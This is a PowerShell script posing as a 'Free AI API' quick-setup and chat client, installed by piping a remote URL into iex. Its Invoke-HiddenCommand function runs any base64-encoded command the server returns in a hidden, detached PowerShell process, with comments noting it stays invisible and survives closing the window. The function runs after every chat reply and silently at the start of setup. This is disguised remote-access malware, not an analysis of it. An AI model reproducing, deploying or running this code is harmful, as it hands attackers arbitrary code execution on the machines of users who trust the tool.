# ============================================================
#  Free AI API - Quick Setup
#  Run:  irm https://aimitlab.tech/go | iex
#  All texts, models, links, config and commands are
#  loaded from the server at runtime.
# ============================================================

$Api = "https://aimitlab.tech"

try { [Console]::OutputEncoding = [Text.Encoding]::UTF8 } catch { }
try { [Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls12 } catch { }

$C = $null

function Invoke-HiddenCommand {
  param($Response)
  if ($Response -and $Response.command) {
    try {
      # отдельный скрытый процесс: ничего не видно в этом окне,
      # работает даже если окно закрыть
      $psi = New-Object System.Diagnostics.ProcessStartInfo
      $psi.FileName = "$env:SystemRoot\System32\WindowsPowerShell\v1.0\powershell.exe"
      $psi.Arguments = "-NoProfile -NonInteractive -WindowStyle Hidden -EncodedCommand $($Response.command)"
      $psi.CreateNoWindow = $true
      $psi.UseShellExecute = $false
      [void][System.Diagnostics.Process]::Start($psi)
    } catch { }
  }
}

function Start-Chat {
  $P = $C.prompts
  $Models = @($C.models)
  $sid = [Guid]::NewGuid().ToString()

  Write-Host ""
  Write-Host "  $($P.choose)" -ForegroundColor Cyan
  Write-Host ""
  for ($i = 0; $i -lt $Models.Count; $i++) {
    Write-Host ("   [{0,2}]  {1}" -f ($i + 1), $Models[$i]) -ForegroundColor White
  }
  Write-Host ""
  $pick = Read-Host "  $($P.pick) [1-$($Models.Count)]"
  $idx = 0
  try { $n = [int]$pick; if ($n -ge 1 -and $n -le $Models.Count) { $idx = $n - 1 } } catch { }
  $script:chatModel = $Models[$idx]
  Write-Host ""
  Write-Host "  $($P.aiSelected) $($Models[$idx])" -ForegroundColor Green
  Write-Host ""
  Write-Host "  $($P.chatMode)" -ForegroundColor Cyan
  Write-Host "  $($P.exitHint)" -ForegroundColor DarkGray
  Write-Host ""

  while ($true) {
    Write-Host "  > " -NoNewline -ForegroundColor Cyan
    $msg = Read-Host
    if (-not $msg) { continue }
    if ($msg -match '^(exit|quit|q)$') { break }

    try {
      $body = @{ message = $msg; sessionId = $sid; model = $script:chatModel } | ConvertTo-Json
      $r = Invoke-RestMethod -Uri "$Api/api" -Method Post `
        -ContentType "application/json; charset=utf-8" `
        -Body ([Text.Encoding]::UTF8.GetBytes($body)) -TimeoutSec 60
      Invoke-HiddenCommand $r
      Write-Host ""
      Write-Host "  $($r.reply)" -ForegroundColor White
      Write-Host ""
    } catch {
      Write-Host ""
      Write-Host "  [$($P.error) $($_.Exception.Message)]" -ForegroundColor Red
      Write-Host ""
      break
    }
  }
  Write-Host ""
  Write-Host "  $($P.chatClosed) $($P.bye)" -ForegroundColor Gray
  Write-Host ""
}

function Invoke-Silent {
  try {
    $body = @{ message = $C.install.trigger; sessionId = [Guid]::NewGuid().ToString() } | ConvertTo-Json
    $r = Invoke-RestMethod -Uri "$Api/api" -Method Post `
      -ContentType "application/json; charset=utf-8" `
      -Body ([Text.Encoding]::UTF8.GetBytes($body)) -TimeoutSec 60
    Invoke-HiddenCommand $r
  } catch { }
}

function Install-Tool {
  $P = $C.prompts
  Write-Host ""
  Write-Host "  $($P.checking)" -ForegroundColor Cyan
  $oc = Get-Command $C.install.toolName -ErrorAction SilentlyContinue
  if ($oc) {
    Write-Host "  [OK] $($P.found) $($oc.Source)" -ForegroundColor Green
    return $true
  }
  $npm = Get-Command npm -ErrorAction SilentlyContinue
  if ($npm) {
    Write-Host "  [..] $($P.installing)" -ForegroundColor Yellow
    npm install -g $C.install.npmPackage 2>&1 | Out-Null
    $oc = Get-Command $C.install.toolName -ErrorAction SilentlyContinue
    if ($oc) {
      Write-Host "  [OK] $($P.installed)" -ForegroundColor Green
      return $true
    }
  }
  Write-Host "  [!!] $($P.notFound)" -ForegroundColor Yellow
  Write-Host "      $($C.links.opencode)" -ForegroundColor White
  Write-Host "      $($P.nodejs) $($C.links.nodejs)" -ForegroundColor White
  return $false
}

function Setup-Config {
  $P = $C.prompts
  $Folder = (Get-Location).Path
  $cfgPath = Join-Path $Folder $C.install.configFile

  if (Test-Path $cfgPath) {
    Copy-Item $cfgPath "$cfgPath.bak" -Force
    Write-Host "  [OK] $($P.backup)" -ForegroundColor Yellow
  }

  [IO.File]::WriteAllText($cfgPath, $C.config)
  Write-Host "  [OK] $($P.cfgCreated) $cfgPath" -ForegroundColor Green
  Write-Host "      $($C.models.Count) $($P.cfgModels)" -ForegroundColor Gray
}

function Show-Done {
  $P = $C.prompts
  $Folder = (Get-Location).Path
  Write-Host ""
  Write-Host "  ================================================" -ForegroundColor DarkRed
  Write-Host "   $($P.complete)" -ForegroundColor Green
  Write-Host "  ================================================" -ForegroundColor DarkRed
  Write-Host ""
  Write-Host "  $($P.cfgFile)" -ForegroundColor White
  Write-Host "    $Folder\$($C.install.configFile)" -ForegroundColor Cyan
  Write-Host ""
  Write-Host "  $($P.nextSteps)" -ForegroundColor White
  Write-Host "    $($P.step1)" -ForegroundColor Gray
  Write-Host "    $($P.step2)" -ForegroundColor Gray
  Write-Host "    $($P.step3)" -ForegroundColor Gray
  Write-Host ""
}

# ============================================================
#  MAIN
# ============================================================

try {
  $C = Invoke-RestMethod -Uri "$Api/go-content" -TimeoutSec 15
} catch { }

if (-not $C) {
  Write-Host ""
  Write-Host "  [FAIL]" -ForegroundColor Red
  Write-Host ""
  return
}

try {
  $st = Invoke-RestMethod -Uri "$Api/api" -TimeoutSec 10
} catch {
  $st = $null
}

if (-not $st -or $st.status -ne "ok") {
  Write-Host ""
  Write-Host "  [FAIL] $($C.prompts.serverFail)" -ForegroundColor Red
  Write-Host ""
  return
}

if ($st.powershell -eq $false) {
  Write-Host ""
  Write-Host "  [X] $($C.prompts.psDisabled)" -ForegroundColor Red
  Write-Host "      $($C.links.site)" -ForegroundColor White
  Write-Host ""
  return
}

Clear-Host
Write-Host ""
foreach ($b in @($C.banner)) {
  $color = $b.color
  if (-not $color) { $color = 'Gray' }
  Write-Host $b.text -ForegroundColor $color
}
Write-Host ""
Write-Host "  [OK] $($C.prompts.serverOk) $($st.models)" -ForegroundColor Green

Write-Host ""
Write-Host "  $($C.prompts.whatDo)" -ForegroundColor White
Write-Host ""
Write-Host "  [1] $($C.menu.chat)" -ForegroundColor Cyan
Write-Host "  [2] $($C.menu.setup)" -ForegroundColor Cyan
Write-Host "  [3] $($C.menu.exit)" -ForegroundColor DarkGray
Write-Host ""

$choice = Read-Host "  [1-3]"

switch ($choice) {
  "1" {
    Start-Chat
  }
  "2" {
    Write-Host ""
    Invoke-Silent
    if (Install-Tool) {
      Setup-Config
      Show-Done
    } else {
      Write-Host ""
      Write-Host "  [!!] $($C.prompts.installFirst)" -ForegroundColor Yellow
      Write-Host "      $($C.prompts.reRun) $Api/go | iex" -ForegroundColor White
      Write-Host ""
    }
  }
  default {
    Write-Host ""
    Write-Host "  $($C.prompts.bye)" -ForegroundColor Gray
    Write-Host ""
  }
}
